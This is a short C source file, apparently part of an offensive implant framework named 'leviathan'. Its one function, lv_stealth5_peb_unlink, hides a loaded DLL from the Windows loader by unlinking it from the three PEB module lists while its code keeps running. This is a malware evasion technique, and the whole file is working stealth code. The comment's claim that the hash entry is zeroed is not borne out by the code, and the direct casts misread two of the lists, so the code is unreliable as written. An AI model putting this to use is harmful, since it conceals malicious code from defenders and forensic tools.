#include "../include/leviathan.h"
/*
 * peb_unlink.c — remove a module from all three PEB Loader lists
 * (InLoadOrder, InMemoryOrder, InInitializationOrder) and zero the
 * hash entry — WITHOUT freeing backing memory. Loader doesn't see it;
 * code keeps running.
 */
void lv_stealth5_peb_unlink(const char*name){
 PEB*peb=(PEB*)__readgsqword(0x60);
 LIST_ENTRY*lists[]={
  &peb->LoaderData->InLoadOrderModuleList,
  &peb->LoaderData->InMemoryOrderModuleList,
  &peb->LoaderData->InInitializationOrderModuleList,
 };
 for(int li=0;li<3;li++){
  LIST_ENTRY*head=lists[li];LIST_ENTRY*e=head->Flink;
  while(e!=head){LDR_DATA_TABLE_ENTRY*ldr=(LDR_DATA_TABLE_ENTRY*)e;
   if(ldr->BaseDllName.Buffer){
    char buf[256];int n=WideCharToMultiByte(0,0,ldr->BaseDllName.Buffer,ldr->BaseDllName.Length/2,buf,255,0,0);buf[n]=0;
    if(!_stricmp(buf,name)){e->Blink->Flink=e->Flink;e->Flink->Blink=e->Blink;break;}
   }
   e=e->Flink;
  }
 }
}
